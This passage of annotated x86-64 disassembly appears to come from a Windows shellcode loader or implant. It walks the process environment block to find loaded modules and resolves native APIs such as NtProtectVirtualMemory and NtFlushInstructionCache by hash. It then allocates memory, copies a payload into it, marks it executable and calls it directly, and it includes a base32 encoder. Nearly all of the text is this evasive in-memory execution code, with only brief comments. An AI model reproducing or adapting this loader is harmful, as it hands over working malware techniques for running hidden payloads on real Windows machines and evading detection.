.L2dc8:
    mov rcx, qword ptr [rax + 0x30]
.L2dcc:
    call qword ptr [r14 + 0x120]
.L2dd3:
    mov r8, rsi
.L2dd6:
    xor edx, edx
.L2dd8:
    mov rax, qword ptr gs:[0x30]
.L2de1:
    mov rax, qword ptr [rax + 0x60]
.L2de5:
    mov rcx, qword ptr [rax + 0x30]
.L2de9:
    call qword ptr [r14 + 0x120]
.L2df0:
    mov r8, r15
.L2df3:
    xor edx, edx
.L2df5:
    mov rax, qword ptr gs:[0x30]
.L2dfe:
    mov rax, qword ptr [rax + 0x60]
.L2e02:
    mov rcx, qword ptr [rax + 0x30]
.L2e06:
    call qword ptr [r14 + 0x120]
.L2e0d:
    mov r8, qword ptr [rsp + 0x60]
.L2e12:
    xor edx, edx
.L2e14:
    mov rax, qword ptr gs:[0x30]
.L2e1d:
    mov rax, qword ptr [rax + 0x60]
.L2e21:
    mov rcx, qword ptr [rax + 0x30]
.L2e25:
    call qword ptr [r14 + 0x120]
.L2e2c:
    mov r8, r13
.L2e2f:
    xor edx, edx
.L2e31:
    mov rax, qword ptr gs:[0x30]
.L2e3a:
    mov rax, qword ptr [rax + 0x60]
.L2e3e:
    mov rcx, qword ptr [rax + 0x30]
.L2e42:
    call qword ptr [r14 + 0x120]
.L2e49:
    mov r8, qword ptr [rsp + 0x58]
.L2e4e:
    xor edx, edx
.L2e50:
    mov rax, qword ptr gs:[0x30]
.L2e59:
    mov rax, qword ptr [rax + 0x60]
.L2e5d:
    mov rcx, qword ptr [rax + 0x30]
.L2e61:
    call qword ptr [r14 + 0x120]
.L2e68:
    mov eax, dword ptr [r14 + 0xa0]
.L2e6f:
    test eax, eax
.L2e71:
    jle short .L2ea4
.L2e73:
    xor ebx, ebx
.L2e75:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2e78:
    mov rax, qword ptr gs:[0x30]
.L2e81:
    mov rax, qword ptr [rax + 0x60]
.L2e85:
    mov r8, qword ptr [r14 + rbx*8 + 0x10]
.L2e8a:
    xor edx, edx
.L2e8c:
    add rbx, 1
.L2e90:
    mov rcx, qword ptr [rax + 0x30]
.L2e94:
    call qword ptr [r14 + 0x120]
.L2e9b:
    cmp dword ptr [r14 + 0xa0], ebx
.L2ea2:
    jg short .L2e78
.L2ea4:
    mov dword ptr [rsp + 0x30], 4
.L2eac:
    xor r9d, r9d
.L2eaf:
    mov rcx, r14
.L2eb2:
    lea rsi, [rsp + 0x88]
.L2eba:
    mov dword ptr [rsp + 0x28], 0x3000
.L2ec2:
    mov rax, qword ptr [r14 + 0xd0]
.L2ec9:
    lea rbx, [rsp + 0x90]
.L2ed1:
    mov rdx, 0xffffffffffffffff
.L2ed8:
    mov qword ptr [rsp + 0x20], rsi
.L2edd:
    mov r8, rbx
.L2ee0:
    mov qword ptr [rsp + 0x88], rax
.L2ee8:
    mov qword ptr [rsp + 0x90], 0
.L2ef4:
    call .L3a10
.L2ef9:
    test eax, eax
.L2efb:
    js .L2f9a
.L2f01:
    mov rcx, qword ptr [rsp + 0x90]
.L2f09:
    test rcx, rcx
.L2f0c:
    je short .L2f7e
.L2f0e:
    mov rdx, qword ptr [r14 + 0xc8]
.L2f15:
    mov r8, qword ptr [r14 + 0xd0]
.L2f1c:
    call .L35d0
.L2f21:
    mov r8, qword ptr [r14 + 0xc8]
.L2f28:
    xor edx, edx
.L2f2a:
    mov rax, qword ptr gs:[0x30]
.L2f33:
    mov rax, qword ptr [rax + 0x60]
.L2f37:
    mov rcx, qword ptr [rax + 0x30]
.L2f3b:
    call qword ptr [r14 + 0x120]
.L2f42:
    mov r9, rsi
.L2f45:
    mov r8, rbx
.L2f48:
    mov rcx, r14
.L2f4b:
    lea rax, [rsp + 0x84]
.L2f53:
    mov dword ptr [rsp + 0x20], 0x20
.L2f5b:
    mov rdx, 0xffffffffffffffff
.L2f62:
    mov qword ptr [rsp + 0x28], rax
.L2f67:
    mov dword ptr [rsp + 0x84], 0
.L2f72:
    call .L3c10
.L2f77:
    call qword ptr [rsp + 0x90]
.L2f7e:
    mov rcx, 0xffffffffffffffff
.L2f85:
    xor r8d, r8d
.L2f88:
    xor edx, edx
/* wait logic: WaitForSingleObject((HANDLE)-1, 0) [rcx=-1, edx=0, r8d=0] (non-blocking wait variant) */
.L2f8a:
    call qword ptr [r14 + 0xf0]   /* wait call: WaitForSingleObject((HANDLE)-1, 0) [rcx=-1, edx=0, r8d=0] (non-blocking wait variant) */
.L2f91:
    xor ecx, ecx
.L2f93:
    call qword ptr [r14 + 0x108]
.L2f9a:
    lea rsp, [rbp - 0x38]
.L2f9e:
    pop rbx
.L2f9f:
    pop rsi
.L2fa0:
    pop rdi
.L2fa1:
    pop r12
.L2fa3:
    pop r13
.L2fa5:
    pop r14
.L2fa7:
    pop r15
.L2fa9:
    pop rbp
.L2faa:
    ret
.L2fab:
    nop
.L2fac:
    nop
.L2fad:
    nop
.L2fae:
    nop
.L2faf:
    nop
.L2fb0:
    push rbp
.L2fb1:
    xor eax, eax
.L2fb3:
    mov rbp, rsp
.L2fb6:
    push r13
.L2fb8:
    mov r13, rcx
.L2fbb:
    mov ecx, 0x45
.L2fc0:
    push r12
.L2fc2:
    push rdi
.L2fc3:
    push rsi
.L2fc4:
    push rbx
.L2fc5:
    mov ebx, edx
.L2fc7:
    and rsp, 0xfffffffffffffff0
.L2fcb:
    sub rsp, 0x4a0
.L2fd2:
    lea r12, [rsp + 0x270]
.L2fda:
    mov rdi, r12
.L2fdd:
    rep stosq
.L2fe0:
    mov rdx, qword ptr gs:[0x60]
.L2fe9:
    movzx eax, byte ptr [rdx + 0xbc]
.L2ff0:
    and eax, 0x70
.L2ff3:
    cmp al, 0x70
.L2ff5:
    je .L31d4
.L2ffb:
    mov r8, qword ptr [rdx + 0x18]
.L2fff:
    jmp short .L300c
.L3001:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L3008:
    sub r8, 1
.L300c:
    cmp word ptr [r8], 0x5a4d   /* literal "MZ" */
.L3012:
    jne short .L3008
.L3014:
    movsxd rax, dword ptr [r8 + 0x3c]
.L3018:
    lea rdx, [rax - 0x40]
.L301c:
    cmp rdx, 0x3bf
.L3023:
    ja short .L3008
.L3025:
    cmp dword ptr [r8 + rax], 0x4550
.L302d:
    jne short .L3008
.L302f:
    mov edx, 0x7cd38ecb   /* API hash 0x7cd38ecb -> RtlFreeHeap */
.L3034:
    mov rcx, r12
.L3037:
    lea rdi, [rsp + 0x30]
.L303c:
    mov rsi, r12
.L303f:
    mov qword ptr [rsp + 0x348], r8
.L3047:
    call .L610
.L304c:
    mov r8, qword ptr [rsp + 0x348]
.L3054:
    mov edx, 0x5a6ec33a   /* API hash 0x5a6ec33a -> sprintf */
.L3059:
    mov rcx, r12
.L305c:
    mov qword ptr [rsp + 0x390], rax
.L3064:
    call .L610
.L3069:
    mov r8, qword ptr [rsp + 0x348]
.L3071:
    mov edx, 0xce1f3910   /* API hash 0xce1f3910 -> NtProtectVirtualMemory */
.L3076:
    mov rcx, r12
.L3079:
    mov qword ptr [rsp + 0x370], rax
.L3081:
    call .L610
.L3086:
    mov r8d, 1
.L308c:
    xor edx, edx
.L308e:
    mov rcx, rax
.L3091:
    mov qword ptr [rsp + 0x3a0], rax
.L3099:
    call .Ldd0
.L309e:
    mov rcx, qword ptr [rsp + 0x3a0]
.L30a6:
    mov word ptr [rsp + 0x3ea], ax
.L30ae:
    call .Laf0
.L30b3:
    mov r8, qword ptr [rsp + 0x348]
.L30bb:
    mov edx, 0x451b6c4c   /* API hash 0x451b6c4c -> LdrGetDllHandleEx */
.L30c0:
    mov rcx, r12
.L30c3:
    mov qword ptr [rsp + 0x400], rax
.L30cb:
    call .L610
.L30d0:
    mov r8, qword ptr [rsp + 0x348]
.L30d8:
    mov edx, 0x12e6f825   /* API hash 0x12e6f825 -> LdrGetProcedureAddress */
.L30dd:
    mov rcx, r12
.L30e0:
    mov qword ptr [rsp + 0x3b0], rax
.L30e8:
    call .L610
.L30ed:
    mov r8d, 1
.L30f3:
    mov edx, 0xfe6e3d5a   /* module-name hash 0xfe6e3d5a -> kernel32.dll */
.L30f8:
    xor ecx, ecx
.L30fa:
    mov qword ptr [rsp + 0x3a8], rax
.L3102:
    mov qword ptr [rsp + 0x260], 0
.L310e:
    mov qword ptr [rsp + 0x268], 0
.L311a:
    call .L7d0
.L311f:
    mov rcx, rax
.L3122:
    mov qword ptr [rsp + 0x268], rax
.L312a:
    call .L3760
.L312f:
    xor r8d, r8d
.L3132:
    xor edx, edx
.L3134:
    mov ecx, 1
.L3139:
    add eax, eax
.L313b:
    lea r9, [rsp + 0x260]
.L3143:
    mov word ptr [rsp + 0x260], ax
.L314b:
    add eax, 2
.L314e:
    mov word ptr [rsp + 0x262], ax
.L3156:
    lea rax, [rsp + 0x350]
.L315e:
    mov qword ptr [rsp + 0x20], rax
.L3163:
    call qword ptr [rsp + 0x3b0]
.L316a:
    mov edx, 0x6e2a0952   /* API hash 0x6e2a0952 -> NtFlushInstructionCache */
.L316f:
    mov rcx, r12
.L3172:
    mov r8, qword ptr [rsp + 0x348]
.L317a:
    call .L610
.L317f:
    mov r8d, 1
.L3185:
    xor edx, edx
.L3187:
    mov rcx, rax
.L318a:
    mov qword ptr [rsp + 0x3c8], rax
.L3192:
    call .Ldd0
.L3197:
    mov rcx, qword ptr [rsp + 0x3c8]
.L319f:
    mov word ptr [rsp + 0x3f0], ax
.L31a7:
    call .Laf0
.L31ac:
    mov rcx, r12
.L31af:
    mov qword ptr [rsp + 0x418], rax
.L31b7:
    call .L37e0
.L31bc:
    mov ecx, 0x45
.L31c1:
    mov r8d, ebx
.L31c4:
    mov rdx, r13
.L31c7:
    rep movsq
.L31ca:
    lea rcx, [rsp + 0x30]
.L31cf:
    call .L2560
.L31d4:
    lea rsp, [rbp - 0x28]
.L31d8:
    pop rbx
.L31d9:
    pop rsi
.L31da:
    pop rdi
.L31db:
    pop r12
.L31dd:
    pop r13
.L31df:
    pop rbp
.L31e0:
    ret
.L31e1:
    nop
.L31e2:
    nop
.L31e3:
    nop
.L31e4:
    nop
.L31e5:
    nop
.L31e6:
    nop
.L31e7:
    nop
.L31e8:
    nop
.L31e9:
    nop
.L31ea:
    nop
.L31eb:
    nop
.L31ec:
    nop
.L31ed:
    nop
.L31ee:
    nop
.L31ef:
    nop
.L31f0:
    test rcx, rcx
.L31f3:
    je short .L3228
.L31f5:
    movsx eax, byte ptr [rcx]
.L31f8:
    xor r8d, r8d
.L31fb:
    sub eax, 0x30
.L31fe:
    cmp eax, 9
.L3201:
    ja short .L321f
.L3203:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3208:
    lea edx, [r8 + r8*4]
.L320c:
    add rcx, 1
.L3210:
    lea r8d, [rax + rdx*2]
.L3214:
    movsx eax, byte ptr [rcx]
.L3217:
    sub eax, 0x30
.L321a:
    cmp eax, 9
.L321d:
    jbe short .L3208
.L321f:
    mov eax, r8d
.L3222:
    ret
.L3223:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3228:
    xor r8d, r8d
.L322b:
    mov eax, r8d
.L322e:
    ret
.L322f:
    nop
.L3230:
    push r12
.L3232:
    mov r12, rdx
.L3235:
    xor r9d, r9d
.L3238:
    xor edx, edx
.L323a:
    push rdi
.L323b:
    push rsi
.L323c:
    mov rsi, r8
.L323f:
    mov r8d, 1
.L3245:
    push rbx
.L3246:
    mov rbx, rcx
.L3249:
    mov rcx, r12
.L324c:
    sub rsp, 0x58
.L3250:
    mov qword ptr [rsp + 0x30], 0
.L3259:
    lea rdi, [rsp + 0x4c]
.L325e:
    mov qword ptr [rsp + 0x28], 0
.L3267:
    mov qword ptr [rsp + 0x20], rdi
.L326c:
    call qword ptr [rbx + 0x218]
.L3272:
    mov edx, 8
.L3277:
    mov rax, qword ptr gs:[0x30]
.L3280:
    mov rax, qword ptr [rax + 0x60]
.L3284:
    mov rcx, qword ptr [rax + 0x30]
.L3288:
    mov eax, dword ptr [rsp + 0x4c]
.L328c:
    lea r8d, [rax + 1]
.L3290:
    call qword ptr [rbx + 0x110]
.L3296:
    mov qword ptr [rsi], rax
.L3299:
    test rax, rax
.L329c:
    je short .L3318
.L329e:
    mov rcx, r12
.L32a1:
    mov qword ptr [rsp + 0x20], rdi
.L32a6:
    mov r9, rax
.L32a9:
    xor edx, edx
.L32ab:
    mov qword ptr [rsp + 0x30], 0
.L32b4:
    mov r8d, 1
.L32ba:
    mov qword ptr [rsp + 0x28], 0
.L32c3:
    call qword ptr [rbx + 0x218]
.L32c9:
    mov r12d, eax
.L32cc:
    test eax, eax
.L32ce:
    jne short .L3300
.L32d0:
    mov rax, qword ptr gs:[0x30]
.L32d9:
    mov rax, qword ptr [rax + 0x60]
.L32dd:
    mov r8, qword ptr [rsi]
.L32e0:
    xor edx, edx
.L32e2:
    mov rcx, qword ptr [rax + 0x30]
.L32e6:
    call qword ptr [rbx + 0x120]
.L32ec:
    add rsp, 0x58
.L32f0:
    mov eax, r12d
.L32f3:
    pop rbx
.L32f4:
    pop rsi
.L32f5:
    pop rdi
.L32f6:
    pop r12
.L32f8:
    ret
.L32f9:
    .byte 0x0f,0x1f,0x80,0x00,0x00,0x00,0x00   /* nop dword ptr [rax] */
.L3300:
    mov r12d, dword ptr [rsp + 0x4c]
.L3305:
    add rsp, 0x58
.L3309:
    pop rbx
.L330a:
    pop rsi
.L330b:
    mov eax, r12d
.L330e:
    pop rdi
.L330f:
    pop r12
.L3311:
    ret
.L3312:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3318:
    add rsp, 0x58
.L331c:
    mov r12d, 0x7a
.L3322:
    pop rbx
.L3323:
    mov eax, r12d
.L3326:
    pop rsi
.L3327:
    pop rdi
.L3328:
    pop r12
.L332a:
    ret
.L332b:
    nop
.L332c:
    nop
.L332d:
    nop
.L332e:
    nop
.L332f:
    nop
.L3330:
    movabs rax, 0x4847464544434241   /* literal "ABCDEFGH" */
.L333a:
    push rbp
.L333b:
    mov r10, rcx
.L333e:
    mov rbp, rsp
.L3341:
    push r15
.L3343:
    push r14
.L3345:
    mov r14, rdx
.L3348:
    movabs rdx, 0x504f4e4d4c4b4a49   /* literal "IJKLMNOP" */
.L3352:
    push r13
.L3354:
    push r12
.L3356:
    mov r12, r9
.L3359:
    push rdi
.L335a:
    push rsi
.L335b:
    movsxd rsi, r8d
.L335e:
    push rbx
.L335f:
    lea r8d, [rsi + rsi]
.L3363:
    movsxd r8, r8d
.L3366:
    and rsp, 0xfffffffffffffff0
.L336a:
    sub rsp, 0x60
.L336e:
    mov qword ptr [rsp + 0x30], rax
.L3373:
    movabs rax, 0x5857565554535251   /* literal "QRSTUVWX" */
.L337d:
    mov qword ptr [rsp + 0x38], rdx
.L3382:
    movabs rdx, 0x3736353433325a59   /* literal "YZ234567" */
.L338c:
    mov qword ptr [rsp + 0x48], rdx
.L3391:
    mov edx, 8
.L3396:
    mov qword ptr [rsp + 0x40], rax
.L339b:
    mov byte ptr [rsp + 0x50], 0
.L33a0:
    mov rax, qword ptr gs:[0x30]
.L33a9:
    mov rax, qword ptr [rax + 0x60]
.L33ad:
    mov rcx, qword ptr [rax + 0x30]
.L33b1:
    call qword ptr [r10 + 0x110]
.L33b8:
    mov qword ptr [rsp + 0x28], rsi
.L33bd:
    mov qword ptr [r12], rax
.L33c1:
    test rsi, rsi
.L33c4:
    je .L34d3
.L33ca:
    xor edi, edi
.L33cc:
    xor esi, esi
.L33ce:
    mov r15d, 3
.L33d4:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L33d8:
    mov rbx, qword ptr [rsp + 0x28]
.L33dd:
    mov edx, 5
.L33e2:
    mov dword ptr [rsp + 0x24], edi
.L33e6:
    mov dword ptr [rsp + 0x20], edi
.L33ea:
    sub rbx, rsi
.L33ed:
    cmp rbx, 5
.L33f1:
    cmova rbx, rdx
.L33f5:
    xor edx, edx
.L33f7:
    lea r13d, [rbx - 1]
.L33fb:
    jmp short .L3429
.L33fd:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3400:
    mov ecx, r10d
.L3403:
    sar r8d, cl
.L3406:
    mov ecx, r8d
.L3409:
    and ecx, 0x1f
.L340c:
    add rax, rdi
.L340f:
    movzx ecx, byte ptr [rsp + rcx + 0x30]
.L3414:
    mov byte ptr [rax + rdx], cl
.L3417:
    add rdx, 1
.L341b:
    cmp rdx, 8
.L341f:
    je .L34b4
.L3425:
    mov rax, qword ptr [r12]
.L3429:
    lea ecx, [rdx + rdx*4]
.L342c:
    mov r10d, r15d
.L342f:
    mov r8d, edx
.L3432:
    mov r11d, ecx
.L3435:
    and ecx, 7
.L3438:
    sar r11d, 3
.L343c:
    sub r10d, ecx
.L343f:
    cmp ebx, r11d
.L3442:
    jle short .L3480
.L3444:
    movsxd r9, r11d
.L3447:
    add r9, rsi
.L344a:
    movzx r8d, byte ptr [r14 + r9]
.L344f:
    test r10d, r10d
.L3452:
    jg short .L3400
.L3454:
    sub ecx, 3
.L3457:
    shl r8d, cl
.L345a:
    mov ecx, r8d
.L345d:
    test r10d, r10d
.L3460:
    je short .L3409
.L3462:
    cmp r13d, r11d
.L3465:
    jle short .L3409
.L3467:
    movzx r9d, byte ptr [r14 + r9 + 1]
.L346d:
    lea ecx, [r10 + 8]
.L3471:
    sar r9d, cl
.L3474:
    mov ecx, r9d
.L3477:
    or ecx, r8d
.L347a:
    jmp short .L3409
.L347c:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L3480:
    mov ecx, dword ptr [rsp + 0x20]
.L3484:
    add ecx, edx
.L3486:
    mov edx, 8
.L348b:
    sub edx, r8d
.L348e:
    movsxd rcx, ecx
.L3491:
    lea r8d, [rdx - 1]
.L3495:
    lea rdx, [rcx + 1]
.L3499:
    add r8, rdx
.L349c:
    jmp short .L34a8
.L349e:
    .byte 0x66,0x90   /* nop */
.L34a0:
    mov rax, qword ptr [r12]
.L34a4:
    add rdx, 1
.L34a8:
    mov byte ptr [rax + rcx], 0x3d
.L34ac:
    mov rcx, rdx
.L34af:
    cmp r8, rdx
.L34b2:
    jne short .L34a0
.L34b4:
    mov eax, dword ptr [rsp + 0x24]
.L34b8:
    add rsi, 5
.L34bc:
    add rdi, 8
.L34c0:
    add eax, 8
.L34c3:
    cmp qword ptr [rsp + 0x28], rsi
.L34c8:
    jbe short .L34d5
.L34ca:
    mov rax, qword ptr [r12]
.L34ce:
    jmp .L33d8
.L34d3:
    xor eax, eax
.L34d5:
    lea rsp, [rbp - 0x38]
.L34d9:
    pop rbx
.L34da:
    pop rsi
.L34db:
    pop rdi
.L34dc:
    pop r12
.L34de:
    pop r13
.L34e0:
    pop r14
.L34e2:
    pop r15
.L34e4:
    pop rbp
.L34e5:
    ret
.L34e6:
    nop
.L34e7:
    nop
.L34e8:
    nop
.L34e9:
    nop
.L34ea:
    nop
.L34eb:
    nop
.L34ec:
    nop
.L34ed:
    nop
.L34ee:
    nop
.L34ef:
    nop
.L34f0:
    push r13
.L34f2:
    mov r13d, r8d
.L34f5:
    mov r8d, 0x40000001
.L34fb:
    push r12
.L34fd:
    mov r12, rdx
.L3500:
    mov edx, r13d
.L3503:
    push rdi
.L3504:
    push rsi
.L3505:
    mov rsi, r9
.L3508:
    xor r9d, r9d
.L350b:
    push rbx
.L350c:
    mov rbx, rcx
.L350f:
    mov rcx, r12
.L3512:
    sub rsp, 0x40
.L3516:
    lea rdi, [rsp + 0x3c]
.L351b:
    mov qword ptr [rsp + 0x20], rdi
.L3520:
    call qword ptr [rbx + 0x220]
.L3526:
    mov edx, 8
.L352b:
    mov rax, qword ptr gs:[0x30]
.L3534:
    mov rax, qword ptr [rax + 0x60]
.L3538:
    mov rcx, qword ptr [rax + 0x30]
.L353c:
    mov eax, dword ptr [rsp + 0x3c]
.L3540:
    lea r8d, [rax + 1]
.L3544:
    call qword ptr [rbx + 0x110]
.L354a:
    mov qword ptr [rsi], rax
.L354d:
    test rax, rax
.L3550:
    je short .L35b8
.L3552:
    mov rcx, r12
.L3555:
    mov qword ptr [rsp + 0x20], rdi
.L355a:
    mov r9, rax
.L355d:
    mov edx, r13d
.L3560:
    mov r8d, 0x40000001
.L3566:
    call qword ptr [rbx + 0x220]
.L356c:
    mov r12d, eax
.L356f:
    test eax, eax
.L3571:
    jne short .L35a0
.L3573:
    mov rax, qword ptr gs:[0x30]
.L357c:
    mov rax, qword ptr [rax + 0x60]
.L3580:
    mov r8, qword ptr [rsi]
.L3583:
    xor edx, edx
.L3585:
    mov rcx, qword ptr [rax + 0x30]
.L3589:
    call qword ptr [rbx + 0x120]
.L358f:
    add rsp, 0x40
.L3593:
    mov eax, r12d
.L3596:
    pop rbx
.L3597:
    pop rsi
.L3598:
    pop rdi
.L3599:
    pop r12
.L359b:
    pop r13
.L359d:
    ret
.L359e:
    .byte 0x66,0x90   /* nop */
.L35a0:
    add rsp, 0x40
.L35a4:
    mov r12d, 1
.L35aa:
    pop rbx
.L35ab:
    mov eax, r12d
.L35ae:
    pop rsi
.L35af:
    pop rdi
.L35b0:
    pop r12
.L35b2:
    pop r13
.L35b4:
    ret
.L35b5:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L35b8:
    add rsp, 0x40
.L35bc:
    mov r12d, 0x7a
.L35c2:
    pop rbx
.L35c3:
    mov eax, r12d
.L35c6:
    pop rsi
.L35c7:
    pop rdi
.L35c8:
    pop r12
.L35ca:
    pop r13
.L35cc:
    ret
.L35cd:
    nop
.L35ce:
    nop
.L35cf:
    nop
.L35d0:
    test rcx, rcx
.L35d3:
    je short .L3600
.L35d5:
    test rdx, rdx
.L35d8:
    je short .L3600
.L35da:
    xor r9d, r9d
.L35dd:
    test r8, r8
.L35e0:
    je short .L35fa
.L35e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L35e8:
    movzx eax, byte ptr [rdx + r9]
.L35ed:
    mov byte ptr [rcx + r9], al
.L35f1:
    add r9, 1
.L35f5:
    cmp r8, r9
.L35f8:
    jne short .L35e8
.L35fa:
    mov rax, rcx
.L35fd:
    ret
.L35fe:
    .byte 0x66,0x90   /* nop */
.L3600:
    xor eax, eax
.L3602:
    ret
.L3603:
    nop
.L3604:
    nop
.L3605:
    nop
.L3606:
    nop
.L3607:
    nop
.L3608:
    nop
.L3609:
    nop
.L360a:
    nop
.L360b:
    nop
.L360c:
    nop
.L360d:
    nop
.L360e:
    nop
.L360f:
    nop
.L3610:
    test rcx, rcx
.L3613:
    je short .L3668
.L3615:
    test rdx, rdx
.L3618:
    je short .L3668
.L361a:
    mov r8, rcx
.L361d:
    sub rsp, 0x28
.L3621:
    mov rcx, rdx
.L3624:
    call .L36d0
.L3629:
    mov rcx, r8
.L362c:
    mov r9, rax
.L362f:
    call .L36d0
.L3634:
    add rax, r8
.L3637:
    test r9, r9
.L363a:
    je short .L365d
.L363c:
    xor ecx, ecx
.L363e:
    .byte 0x66,0x90   /* nop */
.L3640:
    movzx r10d, byte ptr [rdx + rcx]
.L3645:
    mov byte ptr [rax + rcx], r10b
.L3649:
    add rcx, 1
.L364d:
    cmp r9, rcx
.L3650:
    jne short .L3640
.L3652:
    mov rcx, r8
.L3655:
    call .L36d0
.L365a:
    add rax, r8
.L365d:
    mov byte ptr [rax], 0
.L3660:
    add rsp, 0x28
.L3664:
    ret
.L3665:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3668:
    ret
.L3669:
    nop
.L366a:
    nop
.L366b:
    nop
.L366c:
    nop
.L366d:
    nop
.L366e:
    nop
.L366f:
    nop
.L3670:
    test rcx, rcx
.L3673:
    je short .L36a8
.L3675:
    test rdx, rdx
.L3678:
    je short .L36a8
.L367a:
    xor eax, eax
.L367c:
    jmp short .L3689
.L367e:
    .byte 0x66,0x90   /* nop */
.L3680:
    add rax, 1
.L3684:
    cmp r8b, r9b
.L3687:
    jne short .L36a0
.L3689:
    movzx r8d, byte ptr [rcx + rax]
.L368e:
    movzx r9d, byte ptr [rdx + rax]
.L3693:
    test r8b, r8b
.L3696:
    jne short .L3680
.L3698:
    movzx eax, r9b
.L369c:
    neg eax
.L369e:
    ret
.L369f:
    nop
.L36a0:
    movzx eax, r8b
.L36a4:
    sub eax, r9d
.L36a7:
    ret
.L36a8:
    mov eax, 0xffffffff
.L36ad:
    ret
.L36ae:
    nop
.L36af:
    nop
.L36b0:
    test rcx, rcx
.L36b3:
    je short .L36c0
.L36b5:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x36d0 */
.L36ba:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L36c0:
    xor eax, eax
.L36c2:
    ret
.L36c3:
    nop
.L36c4:
    nop
.L36c5:
    nop
.L36c6:
    nop
.L36c7:
    nop
.L36c8:
    nop
.L36c9:
    nop
.L36ca:
    nop
.L36cb:
    nop
.L36cc:
    nop
.L36cd:
    nop
.L36ce:
    nop
.L36cf:
    nop
.L36d0:
    xor eax, eax
.L36d2:
    cmp byte ptr [rcx], 0
.L36d5:
    je short .L36f0
.L36d7:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L36e0:
    add rax, 1
.L36e4:
    cmp byte ptr [rcx + rax], 0
.L36e8:
    jne short .L36e0
.L36ea:
    ret
.L36eb:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L36f0:
    ret
.L36f1:
    nop
.L36f2:
    nop
.L36f3:
    nop
.L36f4:
    nop
.L36f5:
    nop
.L36f6:
    nop
.L36f7:
    nop
.L36f8:
    nop
.L36f9:
    nop
.L36fa:
    nop
.L36fb:
    nop
.L36fc:
    nop
.L36fd:
    nop
.L36fe:
    nop
.L36ff:
    nop
.L3700:
    test rcx, rcx
.L3703:
    je short .L3750
.L3705:
    test rdx, rdx
.L3708:
    je short .L3750
.L370a:
    movzx r9d, byte ptr [rdx]
.L370e:
    mov rax, rcx
.L3711:
    test r9b, r9b
.L3714:
    jne short .L3724
.L3716:
    jmp short .L374f
.L3718:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3720:
    add rcx, 1
.L3724:
    movzx eax, byte ptr [rcx]
.L3727:
    test al, al
.L3729:
    je short .L3750
.L372b:
    cmp r9b, al
.L372e:
    jne short .L3720
.L3730:
    mov r8d, r9d
.L3733:
    xor eax, eax
.L3735:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L3738:
    cmp byte ptr [rcx + rax], r8b
.L373c:
    jne short .L3720
.L373e:
    add rax, 1
.L3742:
    movzx r8d, byte ptr [rdx + rax]
.L3747:
    test r8b, r8b
.L374a:
    jne short .L3738
.L374c:
    mov rax, rcx
.L374f:
    ret
.L3750:
    xor eax, eax
.L3752:
    ret
.L3753:
    nop
.L3754:
    nop
.L3755:
    nop
.L3756:
    nop
.L3757:
    nop
.L3758:
    nop
.L3759:
    nop
.L375a:
    nop
.L375b:
    nop
.L375c:
    nop
.L375d:
    nop
.L375e:
    nop
.L375f:
    nop
.L3760:
    test rcx, rcx
.L3763:
    je short .L3770
.L3765:
    .byte 0xe9,0x16,0x00,0x00,0x00   /* jmp 0x3780 */
.L376a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3770:
    xor eax, eax
.L3772:
    ret
.L3773:
    nop
.L3774:
    nop
.L3775:
    nop
.L3776:
    nop
.L3777:
    nop
.L3778:
    nop
.L3779:
    nop
.L377a:
    nop
.L377b:
    nop
.L377c:
    nop
.L377d:
    nop
.L377e:
    nop
.L377f:
    nop
.L3780:
    cmp word ptr [rcx], 0
.L3784:
    je short .L37cf
.L3786:
    xor eax, eax
.L3788:
    jmp short .L37b3
.L378a:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3790:
    cmp word ptr [rcx + rax*2 + 4], 0
.L3796:
    lea r8, [rax + 2]
.L379a:
    je short .L37bf
.L379c:
    cmp word ptr [rcx + rax*2 + 6], 0
.L37a2:
    lea r8, [rax + 3]
.L37a6:
    je short .L37bf
.L37a8:
    add rax, 4
.L37ac:
    cmp word ptr [rcx + rax*2], 0
.L37b1:
    je short .L37c8
.L37b3:
    cmp word ptr [rcx + rax*2 + 2], 0
.L37b9:
    lea r8, [rax + 1]
.L37bd:
    jne short .L3790
.L37bf:
    mov rax, r8
.L37c2:
    ret
.L37c3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L37c8:
    mov r8, rax
.L37cb:
    mov rax, r8
.L37ce:
    ret
.L37cf:
    xor r8d, r8d
.L37d2:
    jmp short .L37bf
.L37d4:
    nop
.L37d5:
    nop
.L37d6:
    nop
.L37d7:
    nop
.L37d8:
    nop
.L37d9:
    nop
.L37da:
    nop
.L37db:
    nop
.L37dc:
    nop
.L37dd:
    nop
.L37de:
    nop
.L37df:
    nop
.L37e0:
    push rbp
.L37e1:
    mov edx, 0x7718dab0   /* API hash 0x7718dab0 -> NtOpenFile */
.L37e6:
    mov rbp, rsp
.L37e9:
    push rbx
.L37ea:
    mov rbx, rcx
.L37ed:
    and rsp, 0xfffffffffffffff0
.L37f1:
    sub rsp, 0x40
.L37f5:
    mov r8, qword ptr [rcx + 0xd8]
.L37fc:
    call .L610
.L3801:
    mov r8d, 1
.L3807:
    xor edx, edx
